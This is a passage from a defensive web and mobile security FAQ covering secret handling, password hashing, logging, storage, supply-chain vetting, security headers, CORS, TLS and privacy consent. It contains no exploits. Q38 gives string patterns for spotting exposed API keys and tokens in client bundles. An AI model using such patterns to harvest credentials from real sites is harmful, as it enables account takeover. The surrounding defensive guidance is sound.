**Evidence and where to read more.** The gate evidence is the secret inventory (R-SEC-04) plus a secret-scanner run with zero findings; the tooling lives in [sources/security-tooling-repos.md](../sources/security-tooling-repos.md).

### Q38. "But it's minified" -- why is a key in the client bundle still exposed?

**Short answer.** Minification is obfuscation, and obfuscation of a public artifact is theater.

**Why.** The bundle is served to every visitor; "extracting" it is one browser devtools panel or one `curl` away. String search finds `sk_live_`, `AKIA`, `Bearer`, `api[_-]?key` patterns even through mangling; sourcemaps, when shipped, restore the original names; and even without either, every network request the app makes shows the key in the request itself. Minifiers rename variables -- they do not encrypt string literals, because the runtime needs the plaintext.

**The test that settles arguments.** Open the deployed site, view source, and search for the key's distinctive prefix. If a stakeholder still objects, hand them the bundle and a five-minute timer. Law 9 applies: the client is hostile, so anything reachable by a curious user is reachable by a malicious one.

**What to do instead.** Put the privileged call behind an endpoint you control: the client asks your server, your server holds the key and does the work, and the client gets the result. Rate-limit and authorize that endpoint like any other (Q9's "server must still" list).

**Evidence.** S3's bundle-scan line: grep the built artifact for the secret inventory -- zero hits, or a FAIL.

### Q39. How do I rotate secrets, and what triggers an immediate rotation?

**Short answer.** Rotate on a schedule (quarterly is a defensible default), and immediately on suspicion, exposure, or personnel change. Scheduled rotation proves the rotation path works; incident rotation assumes it is about to be needed.

**Why.** A secret that has never been rotated is a secret nobody can change safely: the rotation reveals every place the old value is hard-coded, and discovering that during an incident is the worst moment. R-SEC-32 makes rotation a routine, so the emergency version is a rehearsed procedure.

**Triggers for immediate rotation.**

- The value appears in any log, ticket, chat message, or commit -- including one you deleted (history keeps it, Q37).
- A person with access leaves the team or changes roles.
- A scanner, vendor, or bug report discloses exposure.
- A system holding the secret shows unexplained access.

**The immediate-rotation procedure, compact.**

1. Issue the new value in the secret manager.
2. Update every consumer through the runtime injection path (Q37) -- never by editing files.
3. Verify consumers are healthy, then revoke the old value at the provider.
4. Search logs and history for use of the old value in the window since exposure; treat hits as incidents.
5. Record the window and the search in the incident notes; the S8 exceptions slot or the incident report carries it.

**Evidence.** The rotation runbook plus the last scheduled rotation's timestamp.

### Q40. Which password-hashing settings are defensible?

**Short answer.** A memory-hard KDF -- Argon2id first, scrypt or bcrypt as solid fallbacks -- with per-password random salt, tuned to take roughly a quarter to half a second on your production hardware.

**Why.** Password databases leak; the hash is what stands between the leak and the credentials. Fast hashes (MD5, SHA-1, plain SHA-256) let commodity GPUs test billions of guesses per hour; memory-hard functions make GPU and ASIC parallelism expensive by design. R-SEC-33 carries the rule; A02 in [references/owasp-asvs-threat-modeling.md](../references/owasp-asvs-threat-modeling.md) maps it to the OWASP category.

**Parameter starting points, to tune on your hardware.**

```text
Argon2id:  memory 19 MiB or more, iterations 2+, parallelism 1+  (OWASP-tier minimums; tune upward)
bcrypt:    cost 12+                                             (re-benchmark when hardware changes)
scrypt:    N=2^17, r=8, p=1 as a floor
```

**Companion rules that are part of the same decision.**

- Rehash-and-upgrade transparently on login when parameters or the algorithm change, so old hashes migrate without a reset campaign.
- Store algorithm and parameters with the hash (the modern formats do this inline); never rely on a global config to interpret stored hashes.
- Do not pepper or hand-rolled-combine hashes; the schemes above already do the cryptography.
- breached-password screening at registration and reset (Q32) complements the hash -- it reduces the guesses an attacker needs to try to the ones worth trying.

**Evidence.** The hash of one test password dumped with its parameters (never a real user's row), showing scheme, salt, and cost.

### Q41. What counts as synthetic sample data, and why does "real but anonymized" fail?

**Short answer.** Synthetic means fabricated to look plausible without corresponding to any real person: generated names, `example.com` emails, phone numbers in the reserved test range. "Anonymized real data" usually fails because re-identification is easier than it looks.

**Why.** Sample data ships to places real data would never go on purpose: demo environments, client handovers, screenshots, public repos, AI feature prompts. Anonymization is a research problem, not a find-and-replace -- a dataset where birth date, postcode, and gender survive is re-identifiable for a large share of rows, and unique combinations (the rare surname plus the city) defeat naive masking. S3's line says sample data is synthetic; no real names, emails, or phone numbers. Law 9 again: treat the destination of every copy as hostile or at least careless.

**What passes.**

- A generator seeded for reproducibility, producing plausible but fabricated records.
- Reserved test values: `user@example.com`, the 555 phone range, test card numbers from the payment provider's sandbox.
- Real-looking volume and shape (so performance testing means something) with zero real identifiers.

**What fails review.**

- Production dumps with emails masked by `*`.
- "An old employee's data, it's fine, they left."
- A friend's phone number "because the SMS test needs a real one" -- use the provider's sandbox.

**Evidence.** The generator (or its config) and one sample dump.

### Q42. What is the logging discipline for sensitive values?

**Short answer.** Logs never receive tokens, passwords, session ids, full payment numbers, health or financial fields, or addresses. The logger is configured once to scrub; nobody relies on remembering.

**Why.** Logs have the widest readership of any data store: on-call engineers, log vendors, dashboards, retention copies, and whoever gains read access to the pipeline. A token in a log is a secret copy in a system built for searchability (Q37's rule about copies). S3 states it for client-side logging (console, analytics events, URLs); the same discipline covers server logs, and R-SEC-52's vendor-flow documentation extends it to third parties.

**The working rules.**

- Scrub at the logger layer: a redaction list applied to known field names, plus a deny-by-default policy for new sensitive fields.
- URLs are a leak channel -- query strings carry tokens in bad designs; keep secrets out of URLs entirely so access logs cannot capture them.
- Analytics events are logs: event payloads pass the same scrub list (S3 line).
- Correlation without exposure: log a stable hash of an identifier where correlation is needed, never the identifier itself.
- Decide retention up front; sensitive-adjacent logs get shorter retention and tighter read access.

**Evidence.** One sample log line after scrubbing is in the evidence packs of [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md), precisely because a scrubbed line is checkable and an assertion is not.

### Q43. How should storage buckets be configured so default access is safe?

**Short answer.** Private by default; every public path is an explicit, signed, expiring exception. Public-read buckets are how databases end up downloadable.

**Why.** Bucket misconfiguration is a leading breach cause because the mistake is invisible in the app: the code works the same either way, and the exposure only shows up in the storage console or a scanner. R-SEC-35 states the default; the "each remote request is justified" habit from S2 keeps the public surface from growing quietly.

**The configuration contract.**

- Bucket-level access: private; no wildcard public grants; account-level policies reviewed on the rotation schedule (Q39).
- Public needs are served by short-lived signed URLs (minutes to hours) or a dedicated distribution layer with an allowlisted prefix, never by making the bucket readable.
- User uploads land in per-tenant or per-user prefixes with server-side path construction -- user-controlled key components are traversal and overwrite vectors (Q36).
- Object integrity: server-side encryption on, versioning on for anything valuable (deletion and overwrite are both attacks).
- Listing is a permission like any other: most consumers need get-object on specific keys, not list-bucket.

**Evidence.** The bucket policy exported and one signed URL's expiry shown.

### Q44. What does "deletion reaches every copy" require?

**Short answer.** The delete operation fans out to every store that holds the record: primary database, caches, search indexes, object storage, analytics exports, and the backup rotation -- the last one on its documented schedule.

**Why.** A record that dies in the primary but lives in the search index or yesterday's backup is not deleted; it is deleted-shaped. Erasure obligations (R-SEC-36, and the privacy rules in [rules/security-rule-catalog.md](../rules/security-rule-catalog.md)) make the fan-out explicit because backups are append-only by design and caches are optimized to keep things.

**The inventory that makes this tractable.** The data map from R-SEC-04's surface work: every store listed with its copy of the record type. For each store, the deletion path and its timing:

```text
primary DB        -> row delete, cascades enforced   (immediate)
caches            -> invalidate on write path        (immediate)
search index      -> delete document, reindex check  (minutes)
object storage    -> delete objects by prefix        (immediate)
derived exports   -> exclude on next regeneration    (scheduled)
backups           -> expire per rotation window      (documented, days to weeks)
```

**The honest disclosure.** Backups are the one place where "immediately" usually cannot be true; the disclosure is a stated maximum window ("erasure completes in backups within 30 days"), documented in the privacy surface (Q62), not a pretend delete.

**Evidence.** One erasure request walked through the map with timestamps per store.

### Q45. Where do encryption-at-rest keys live, and what mistakes are common?

**Short answer.** Keys live in a key manager (cloud KMS, Vault-class store), separate from the data they encrypt, with rotation supported. The common mistake is the key stored next to the data -- same database, same disk, same backup -- which converts encryption into a speed bump.

**Why.** The threat model for at-rest encryption is a dump of one store: a leaked database file, a stolen disk, an exported table. Encryption helps only if the key was not dumped alongside. R-SEC-34 states the separation; the backup copy in Q44's map must not contain the key either.

**The working rules.**

- Envelope encryption for volume-level needs (the KDF of the storage layer), field-level encryption for the fields whose exposure alone is the harm (health, financial, credentials).
- Key rotation on a schedule with re-encryption or dual-key reads handled by the key manager, so rotation is an operation, not a migration project.
- Access to keys is an authorization surface: the service identity that may use a key is allowlisted, and key-use audit logs exist (this ties into A09's logging category in [references/owasp-asvs-threat-modeling.md](../references/owasp-asvs-threat-modeling.md)).
- Never encrypt with a hardcoded key, a derived-from-source key, or a key in an environment file committed to the repo -- that is Q37's rule wearing encryption clothes.

**Evidence.** The key policy (who may use what) and one field-level call site showing the key reference resolved from the manager.

## 7. Third-party and supply chain (Q46-Q53)

### Q46. What is the actual contract for adding a dependency?

**Short answer.** Pin the version, commit the lockfile, record why it exists, and keep it scannable in CI. The decision is a security decision because the dependency's code runs with your code's privileges.

**Why.** Supply-chain failures arrive through ordinary-looking additions: a convenience library that pulls a transitive dependency with a published advisory, an abandoned package whose namespace gets repurposed, a "minor version" that adds a phone-home. R-SEC-37 and R-SEC-39 split the contract into mechanics (pinning) and judgment (vetting); law 13 ("attack surface grows monotonically") in [laws/security-laws.md](../laws/security-laws.md) explains why every addition is permanent-feeling.

**The vetting pass before adoption, five minutes well spent.**

- Maintenance signals: recent commits, responsive maintainers, downloads, open-issue health.
- Provenance: who publishes it, does the repo match the package, is there a signed release or provenance attestation where the ecosystem supports it.
- Transitive weight: how many dependencies does it drag in; can a smaller or stdlib option do the job (law 4, economy of mechanism).
- Need: is the "why it exists" sentence writable in the decision record? If not, the dependency is a mood, not a decision.

**Evidence.** The lockfile diff in the PR, the decision record line, and the CI scan output showing the new tree clean.

### Q47. How do I pin third-party scripts, and what does SRI actually buy?

**Short answer.** Pin the exact version, add the integrity attribute, load with `crossorigin`, and keep the count minimal. SRI makes the browser refuse a script whose bytes changed -- it turns a CDN or vendor compromise into a broken page instead of a breached page.

**Why.** A script tag pointing at `latest` delegates your page's script privileges to someone else's release pipeline, and to whoever can compromise it. The S2 gate lines carry this; A08 in [references/owasp-asvs-threat-modeling.md](../references/owasp-asvs-threat-modeling.md) is the OWASP mapping (software and data integrity).

**The shape that passes.**

```html
<script
  src="https://cdn.example.com/lib/4.2.1/lib.min.js"
  integrity="sha384-<computed-hash>"
  crossorigin="anonymous"
  referrerpolicy="no-referrer"></script>
```

**The honest caveats.**

- SRI applies to static files, not to scripts that themselves load more scripts (many analytics tags) -- for those, the control is the CSP allowlist (Q54) plus a vendor you have assessed, not the hash.
- Hashes change with every pinned update; the update step must regenerate them, so automate the pair (version + hash) in one tooling step.
- Self-hosting beats SRI where it is feasible: fewer origins, no third-party availability dependency, full control of the bytes.

**Evidence.** The script tags with integrity attributes, plus the CSP `script-src` line showing the origin allowlist.

### Q48. When do iframes and embedded widgets become my problem?

**Short answer.** The moment they are on your page, their permissions are your page's permissions unless you fence them: `sandbox` with the narrowest allowlist, an explicit `allow` list, and a vetted origin.

**Why.** An iframe without sandbox runs the embedded code with everything the embedder's origin allows; the `allow` attribute grants feature access (camera, clipboard, payment APIs) that the embedded page then exercises under your page's user gesture context. R-SEC-40 scopes frames, widgets, and SDKs; Gate H in [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) is the third-party integration gate for exactly this class.

**The default-hardened frame.**

```html
<iframe
  src="https://vendor.example.com/embed/..."
  sandbox="allow-scripts allow-forms"
  allow=""
  referrerpolicy="no-referrer"
  title="Vendor widget"></iframe>
```

**Working rules.**

- Start from `sandbox=""` (fully fenced) and add one token per demonstrated need; `allow-scripts allow-same-origin` together on same-origin content defeats the sandbox -- avoid that pair.
- The `allow` attribute stays empty unless the widget documents a feature need; revisit when the vendor does.
- Post-message interfaces: validate `origin` on every message, and do not accept wildcard-target messages from embedded frames.
- Payment, chat, and video vendors get the Gate H lines (webhook verification Q52, data-flow documentation Q65) in addition to the frame fencing.

**Evidence.** The frame tags with their sandbox tokens and the justification for each token.

### Q49. Do analytics and fonts really need justification?

**Short answer.** Yes -- every remote request is a trust decision, a privacy disclosure, and a performance cost. "It came with the template" is not justification.

**Why.** Analytics tags execute third-party code on every page view (Q47's risk), report user behavior to vendors (Q65's data-flow duty), and are the classic vehicle for supply-chain attacks because nobody re-reads them after setup. Fonts are smaller risk but still remote requests that leak user data (IP, referer) and add latency; self-hosting them is nearly free. S2's line ("no analytics, fonts, or widgets loaded without need") and S6's consent rules (Q63) together make the inventory honest.

**The working pass.**

- Inventory every third-party request per page (R-SEC-05's inventory covers exactly this); name the purpose and the data it receives.
- Cut: anything without a purpose sentence, duplicates of the same vendor, tags for features that shipped long ago.
- Fence what stays: pinned versions and SRI where possible (Q47), CSP allowlist entries (Q54), consent gating for non-essential tags (Q63).
- Prefer self-hosted or first-party alternatives for fonts and simple metrics.

**Evidence.** The per-page third-party inventory with the keep/cut marks.

### Q50. How do I triage dependency alerts without drowning?

**Short answer.** Triage by exploitability, not by score alone: does the vulnerable code path exist in our use, is it reachable from our inputs, and what is the fix version? Then remediate inside a written SLA (R-SEC-41).

**Why.** Alert volume is unbounded; a queue ordered by score buries the reachable critical under the unreachable ones. The triage questions are cheap and they are the ones a reviewer will ask.

**The triage sequence per alert.**

1. **Path exists?** Does our code call the vulnerable function or configuration? Dependency-tree tools and the advisory's "patched in" note answer the first half.
2. **Reachable?** Is the path reachable from any input we accept -- user input, webhook payloads, file contents, third-party responses (Q2's untrusted definition)?
3. **Fix available?** Upgrade path exists: bump, patch release, or hold with a mitigation (a config change, a WAF rule, removing the feature flag).
4. **Severity honestly?** Score with exploitability context; a "critical" with no reachable path is a scheduled upgrade, not an incident.

**The SLA table this maps to.**

| Reachable + no fix | Reachable + fix exists | Unreachable |
|---|---|---|
| Mitigate now, escalate, track as exception | Upgrade inside days per written SLA | Scheduled upgrade window, record the reasoning |

**Evidence.** The scan report, the triage decision per alert, and the upgrade PR. The tooling list is in [sources/security-tooling-repos.md](../sources/security-tooling-repos.md).

### Q51. What makes a package "abandoned," and what do I do when I find one?

**Short answer.** No releases or maintainer response for a long window against an active ecosystem, open security issues with no movement, and no fork with continuity. The response is: plan the exit -- replace, vendor, or fork with ownership -- before the advisory lands, not after.

**Why.** Abandoned packages fail twice: their vulnerabilities never get patched, and their published names become takeover targets (a new maintainer repurposing the namespace). A06 in [references/owasp-asvs-threat-modeling.md](../references/owasp-asvs-threat-modeling.md) ("vulnerable and outdated components") is the mapping; S2's line notes abandoned packages explicitly.

**The response ladder.**

1. **Replace with stdlib or an in-tree function** when the package is small -- most abandoned utilities are a few dozen lines of code you now own outright (law 4).
2. **Move to the maintained fork** where the ecosystem has converged on one, with the same pinning contract (Q46).
3. **Vendor and own it** when replacement is expensive and the surface is small: copy the code, add tests, accept the maintenance duty explicitly.
4. **Hold with mitigation** only with a written exception: no untrusted input reaches the vulnerable path, and the review date is on the calendar.

**Evidence.** The decision record updated with the choice and the follow-up date.

### Q52. How do I authenticate a webhook or vendor callback?

**Short answer.** Verify a signature over the raw body with a shared secret or the vendor's public key, inside a replay window, before the body is parsed or trusted. Treat the payload as untrusted input even after the signature verifies.

**Why.** Webhook endpoints are unauthenticated-by-design URLs; without signature verification, anyone who finds the URL can POST fake events ("payment succeeded") and drive your state machine. R-SEC-42 carries the rule; Gate H's webhook lines are the per-vendor checks.

**The verification contract, generically.**

```text
1. Read the raw body; compute the signature over exactly those bytes.
2. Compare in constant time (Q24) against the header value.
3. Check the timestamp/window in the signed material; reject outside it (replay).
4. Resolve the key by vendor and key-id from your own store -- never from the request body (JWT kid lesson, Q22).
5. Only then parse and dispatch; still validate the parsed payload against the schema (Q29).
```

**The common mistakes.** Verifying a re-serialized body (whitespace and key order differ; the signature fails or, worse, is skipped); trusting the key id or event id from the request; ignoring the replay window; and treating the delivery as a read (retries mean your handler must be idempotent -- Q35's contract applies to webhook processing too).

**Evidence.** The handler code path plus one replayed and one forged request rejected in a test.

### Q53. Is it safe to trust a vendor SDK just because the vendor is reputable?

**Short answer.** Reputation moves the prior, not the guarantee: SDKs still ship vulnerabilities, pull their own dependency trees, and update their behavior. The trust decision is per-version and per-integration, with the same pinning, fencing, and scanning as any dependency.

**Why.** Vendor SDKs are code you run with your privileges, often doing more than their visible job (telemetry, device fingerprinting, additional endpoints). Gate H exists because integration risk is its own class; law 3 (defense in depth) says the vendor's controls are one layer, not the control.

**The integration pass.**

- Pin the version; read the changelog on updates; scanning covers the SDK's tree like any other (Q50).
- Data-flow documentation: what the SDK collects and sends, documented before it runs (Q65; R-SEC-52).
- Permissions: the SDK's requested permissions and features are reviewed against need (Q48's allow attribute, platform permissions on mobile).
- Fail-safe behavior: what happens to your page or app when the SDK fails to load or its endpoint is down -- the feature must degrade, not break (Q70).

**Evidence.** The integration decision record: version, data flows, permissions, degradation behavior.

## 8. Headers and transport (Q54-Q61)

### Q54. What does a strict CSP look like, and how do I migrate without breaking everything?

**Short answer.** `default-src 'self'` with explicit additions only, no `unsafe-inline` for scripts, nonces or hashes for the inline scripts that remain. Migrate with report-only mode, fix what the reports show, then enforce.

**Why.** CSP is the blast-radius control for XSS: even when injection lands (Q10), a script-allowlisting policy stops the payload from loading. `unsafe-inline` for scripts voids most of that value, which is why R-SEC-44 and S5 both push the strict shape. The baseline from [collestro-secure.md](../../collestro-secure/SKILL.md):

```text
Content-Security-Policy:
  default-src 'self';
  script-src 'self';
  style-src 'self';
  img-src 'self' data:;
  frame-ancestors 'none';
  base-uri 'self';
  form-action 'self'
```

**The migration sequence, so the app does not break (also Q74).**

1. Ship the strict policy with `Content-Security-Policy-Report-Only` and a report endpoint.
2. Read the violation reports: each one names a resource or inline usage that the policy would block.
3. Fix by category -- move inline handlers to listeners, replace `eval`-family code (Q10), add pinned third parties to `script-src` explicitly, move styles into files or add style-src entries deliberately.
4. Flip to enforcing when reports are quiet for a release cycle; keep the report endpoint (it also catches regressions and new injection attempts).

**Evidence.** The enforced header from a live response plus the report endpoint's regression log.

### Q55. Why HSTS, and what does `includeSubDomains` and `preload` commit me to?

**Short answer.** HSTS tells browsers to refuse http for your domain for the max-age period, killing downgrade and cookie-stripping attacks over insecure networks. `includeSubDomains` extends it to every subdomain; `preload` gets you into the browser-built list, which is effectively permanent.

**Why.** Without HSTS, the first request to your site can be downgraded to http by anyone on the path (open wifi, hostile proxy), and the Secure cookie never gets set because the session started on plaintext (Q21's flag is useless if the attacker controls the first hop). R-SEC-43 states the rule; the S5 baseline value is `max-age=63072000; includeSubDomains`.

**The commitments to understand before adding directives.**

- `includeSubDomains`: every subdomain must serve https, including ones you do not control yet and internal tools on subdomains -- audit before adding, or hosts break for the max-age duration.
- `preload`: entry removal is slow (browser releases); thepreload list requirements include the long max-age and the subdomain coverage, so treat it as a one-way-ish door.
- Rollout pattern: short max-age first, verify all hosts and subdomains on https, then raise max-age and add `includeSubDomains`, then consider `preload`.

**Evidence.** The response header from the apex and a sample subdomain, both showing https-enforcement.

### Q56. Which other headers belong on every response, and what does each do?

**Short answer.** The S5 baseline four: `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, `Permissions-Policy` with features denied by default, and the caching directives that match the response's sensitivity (Q60). R-SEC-45 is the "full baseline on every response" rule.

**Why each one earns its place.**

- `nosniff`: stops browsers from sniffing a response into a script or style type -- the control that makes Q36's uploaded-file serving safe when paired with a correct Content-Type.
- `Referrer-Policy: strict-origin-when-cross-origin`: stops full URLs (with paths, query strings, and any token-shaped parts) leaking to third parties via the Referer header.
- `Permissions-Policy: camera=(), microphone=(), geolocation=()`: denies powerful features you do not use, so an injected script or a rogue embed cannot prompt for them. Allow features per page where a feature is genuinely used.
- `frame-ancestors 'none'` inside CSP (or X-Frame-Options: DENY as the legacy fallback): the clickjacking control Q71 expands on.

**A production response header block, for reference.**

```text
Content-Security-Policy: default-src 'self'; frame-ancestors 'none'; ...
Referrer-Policy: strict-origin-when-cross-origin
X-Content-Type-Options: nosniff
Permissions-Policy: camera=(), microphone=(), geolocation=()
Strict-Transport-Security: max-age=63072000; includeSubDomains
Cache-Control: no-store            <- for anything sensitive (Q60)
```

**Evidence.** One `curl -sI` dump per environment; the gate lines expect the dump, not the config file alone.

### Q57. How should CORS be configured, and what does "credentials" change?

**Short answer.** CORS is a server-side allowlist of origins you decided to trust; with credentials, the origin echo must be exact and the wildcard is forbidden. The server decides; the browser enforces; attackers ignore it.

**Why.** The Same-Origin Policy stops site A reading site B's responses; CORS is how B explicitly relaxes that for chosen origins. The confusion pattern: teams treat `Access-Control-Allow-Origin` as an incoming filter -- it is not. Requests from any origin reach your server (that is why authorization is server-side, law 12); CORS only decides whether the browser lets the calling site read the response. R-SEC-46 carries the rule.

**The working configuration rules.**

- Allowlist exact origins (`https://app.example.com`), not suffix matches; reflect `Origin` only when it matches the list, and never reflect it blindly with `Allow-Credentials: true` -- that combination is the classic CORS bypass.
- `Access-Control-Allow-Credentials: true` only where cookies or auth headers must flow, and pair it with exact origins and a narrow `Access-Control-Allow-Headers`.
- Preflight (`OPTIONS`) handling is part of the config: answer it correctly (methods, headers, max-age) or the real requests fail (Q75's troubleshooting).
- Subdomain trust is a decision: allowing `*.example.com` means every subdomain's content, including a compromised one, can read responses.

**Evidence.** The CORS middleware config and one preflight+actual pair of requests from an allowed and a disallowed origin.

### Q58. Why does content type discipline matter on downloads and uploads?

**Short answer.** Browsers act on Content-Type; lie about it (or let it be sniffed) and documents execute. The pair that keeps user-supplied files inert: serve with the honest type plus `X-Content-Type-Options: nosniff`, and prefer `Content-Disposition: attachment`.

**Why.** An HTML file served as `text/html` runs scripts in your origin; a polyglot file (valid image and valid script) served without nosniff gets interpreted as the dangerous type. Q36 covers upload-side verification; this question is the serve side, and together they close the storage-and-delivery loop (S5 and S7 lines).

**The serving rules.**

- Compute and send the true type yourself (from the verification at upload, stored with the object); do not trust client-supplied Content-Type.
- Always send `nosniff` (Q56).
- For user-supplied content that only needs downloading, `Content-Disposition: attachment; filename="..."` with a server-controlled filename -- user-supplied filenames in headers are also a header-injection surface, so sanitize them.
- SVG is markup: serve user-supplied SVG only from a separate origin or with `Content-Security-Policy: sandbox` on the response (Q15).

**Evidence.** A `curl -sI` of one uploaded object showing type, nosniff, and disposition.

### Q59. What transport settings matter beyond https?

**Short answer.** Modern TLS versions only, sane cipher configuration from a maintained guide, certificate automation, and no mixed content. https-with-old-TLS is a smaller version of no-https.

**Why.** Protocol and cipher choices are the difference between a certificate being present and a channel being private; and mixed content (https page loading http assets) leaks and enables tampering of exactly the assets the page trusts. A02 in [references/owasp-asvs-threat-modeling.md](../references/owasp-asvs-threat-modeling.md) is the category; HSTS (Q55) complements by killing downgrades.

**The working list.**

- TLS 1.2 minimum, 1.3 preferred; disable the older protocols outright.
- Cipher and curve selection from a current maintained guide (the sources in [sources/security-tooling-repos.md](../sources/security-tooling-repos.md) list the config generators) rather than hand-picked from memory.
- Automated issuance and renewal; expiry monitoring with an alarm before the deadline, because expiry is the most common https outage.
- Mixed content: the browser already blocks active mixed content, but passive leaks (http images) remain -- resolve them, since they are also Q49's unjustified remote requests.
- Redirect discipline: one hop http-to-https at most, and the redirect preserves the path (a stripped path breaks deep links and sometimes session resumes).

**Evidence.** A TLS configuration scan of the production host in the evidence pack.

### Q60. Which caching decisions are security decisions?

**Short answer.** Anything per-user is `Cache-Control: no-store`; shared caches may hold only public, per-user-independent responses; and "private" in cache-control means "this one browser may store", not "this is safe on a shared proxy".

**Why.** A cached response served to the wrong user is a data breach with no attacker: shared proxies, browser back-button caches, and intermediary caches all serve what they stored. R-SEC-48 marks sensitive responses no-store and keeps caches honest. The classic failures: an authenticated JSON endpoint cached by a CDN for everyone; a logged-out marketing page cached with the logged-in variant's fragments.

**The decision table.**

| Response kind | Directive | Reasoning |
|---|---|---|
| Per-user, sensitive | `Cache-Control: no-store` | No copy anywhere beyond the requester |
| Per-user, low sensitivity | `Cache-Control: private, max-age=...` | Browser-only caching |
| Public, stable | `public, max-age=...` plus immutable for hashed assets | CDN-friendly, safe |
| Error responses | `no-store` | Errors often echo request context |

**The trap to check.** Static asset pipelines that fingerprint filenames may cache aggressively, but the HTML that references them is per-deploy and sometimes per-user -- cache the assets, no-store the referencing page when it embeds user context.

**Evidence.** Header dumps from one public and one sensitive endpoint showing the difference.

### Q61. Do mobile apps need the same transport hardening?

**Short answer.** The same requirements in platform vocabulary: https everywhere, no cleartext policy enabled, certificate configuration deliberate, and debug transport off in release builds. Gate E in [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) carries the Android-flavored lines.

**Why.** The mobile threat model adds hostile networks with captive portals and device-level proxies; the platform defaults are safer than the web but only if you do not opt out. The Android specifics (from Gate E and the app security reference [references/application-security-and-anti-re.md](../references/application-security-and-anti-re.md)):

- `android:usesCleartextTraffic="false"` (or a network security config that permits only the domains that genuinely need an exception, each justified).
- Network security config pins the certificate or public key set where the app's threat model justifies pinning -- with a documented backup plan, because pinning without one bricks the app on rotation day.
- Release builds strip debug-only transports (staging endpoints, proxy trust) -- the config that trusts user CAs belongs to debug builds only.
- Certificate rotation rehearsal: the pinning setup and the rotation runbook tested on a schedule, mirroring Q39's rotation discipline.

**Evidence.** The release manifest and network security config, plus one MITM-tool refusal demonstration on a test device.

## 9. Privacy (Q62-Q67)

### Q62. What does "collect the minimum" mean when a feature wants more data?

**Short answer.** Every field justifies itself with the feature it serves; the default is absence, and the burden of proof is on the collector. R-SEC-49 states it; S6's line says label why each field is needed.

**Why.** Data collected "because we might need it" is liability without function: it expands the breach blast radius (Q45's encryption is moot for data you do not hold), it expands the erasure surface (Q44's copy map), and it invites scope creep in every vendor integration (Q65). Law 1 (least privilege) applied to data.

**The working test per field.**

- Which feature consumes it, and does the feature break without it? If not, cut it.
- Can the need be met with a less identifying shape (aggregate, bucketed, ephemeral)? Prefer that shape.
- What is the retention and deletion path for this field specifically (Q44's map lists it)?
- Is the justification written where the user can see it (the form labels it, the privacy surface mentions it)?

**The sign-off artifact.** A small table per feature -- field, purpose, retention, consumer -- reviewed at the gate; it becomes the evidence for S6 and the source for the privacy surface's honest description.

### Q63. What does consent enforced in code mean, beyond the banner?

**Short answer.** Consent is a state the code respects: before consent, the non-essential tags, scripts, and calls do not load and do not fire; the banner's "Reject" is as easy as "Accept"; and the state is changeable later, with the change taking effect.

**Why.** A banner that records "no" while the analytics tag fires anyway is a compliance artifact covering a dark pattern. S6's lines make the honesty requirements explicit: explicit and reversible consent, no pre-checked marketing boxes, equal-weight choices. R-SEC-50 carries the "enforce in code" rule.

**The implementation contract.**

- A consent state object the tag loader consults before injecting anything non-essential; essential (first-party, functional) tags are the only pre-consent calls.
- The banner: Accept and Reject visually equal, no "continue implies consent" wording, and no interface where rejecting takes longer than accepting.
- Granularity where categories differ (essential, analytics, marketing) with per-category toggles that the tag loader re-reads.
- Change-of-mind path: the settings entry point is discoverable (footer or settings), and revoking stops the calls -- verifying this needs the network inspector, not trust (Q49's inventory lists what to watch).
- Consent is logged (when, what, to which policy version) so the audit trail exists.

**Evidence.** The tag loader's gating code plus one network trace before and after "Reject".

### Q64. What must an export-and-erasure path include to be real?

**Short answer.** Export: the user's data in a portable format, complete across stores. Erasure: the fan-out of Q44 with a stated completion window and a confirmation to the user. Both authenticated, both rate-limited, both tested.

**Why.** R-SEC-51 requires working paths because broken ones are worse than absent ones -- they create the appearance of compliance. The gate evidence is a walked-through request, not a policy page.

**The export contract.**

- Coverage: the data map (Q44) drives it; every store with personal data appears in the export or is listed as excluded with a reason.
- Format: machine-readable (JSON or CSV per dataset), with enough structure to be useful, delivered authenticated to the requester.
- Safety: the export itself is a sensitive document -- delivered via the same download discipline as Q58 (authenticated link, expiring), logged, and never emailed in cleartext.

**The erasure contract.**

- Identity verification without creating a new bypass (the verification path must not let an attacker erase someone else's account with a stolen email).
- The fan-out map with timestamps (Q44's table), including the backup window disclosed honestly.
- Third parties: vendors holding copies get deletion calls too (Q65's flow list is the checklist of who to call).

**Evidence.** One executed request of each kind with the artifact list.

### Q65. What must be documented before data flows to a vendor?

**Short answer.** Which data, for what purpose, where it goes, who can access it, how long it is kept, how it is deleted, and what happens on breach -- written before the first byte moves. R-SEC-52 is the rule; Gate H checks it per integration.

**Why.** Vendor flows are data exports you do not control; the documentation is what makes the flow auditable and what tells you whom to call when something goes wrong (Q44's fan-out and Q39's rotation both depend on this list).

**The per-vendor record.**

- Data inventory: fields and types sent (from Q62's table), including what the SDK collects silently (Q53's pass).
- Purpose and necessity: why the flow exists, which feature it serves (Q49's justification habit).
- Contract basics: retention, deletion on termination, subprocessors, breach notification terms.
- Technical facts: endpoints, regions, encryption in transit and at rest, and the SDK's version pinned per Q46.
- Off-switch: how the feature degrades when the vendor is down or when consent is revoked (Q63).

**The maintenance habit.** The record is reviewed when the SDK version changes, when a new field starts flowing, and on the privacy review cadence -- a stale record is a finding, not a formality.

**Evidence.** The vendor record next to the integration PR.

### Q66. What are the dark patterns the gate looks for, concretely?

**Short answer.** Interfaces where the honest choice is structurally harder: asymmetric buttons, pre-checked boxes, confirmshaming language, forced continuity, and obstruction paths. S6 names them; the review finds them by walking the flow once with the intent "what does the user actually want".

**Why.** Dark patterns convert interface craft into consent manufacturing; law 8 (psychological acceptability) runs in both directions -- security and privacy interfaces that fight the user produce bad outcomes for both sides.

**The concrete list with the corrections.**

| Pattern | Looks like | Correction |
|---|---|---|
| Asymmetric choices | Big "Accept all", ghost "Reject" | Equal visual weight, equal effort |
| Pre-checked consent | Marketing boxes ticked by default | All optional boxes start empty |
| Confirmshaming | "No thanks, I hate savings" | Neutral label: "Reject" |
| Obstructed exit | Deletion behind 5 prompts and a chat | Direct path, same count of steps as signup |
| Forced continuity | Cancel only by email before renewal | In-product cancel, confirmation shown |
| Misleading defaults | "Privacy mode" that shares anyway | Default state matches the label |

**Evidence.** Screenshots of each consent and deletion flow with the corrections applied; the S6 line marks pass per flow.

### Q67. Which contexts get stricter defaults, and what do those defaults change?

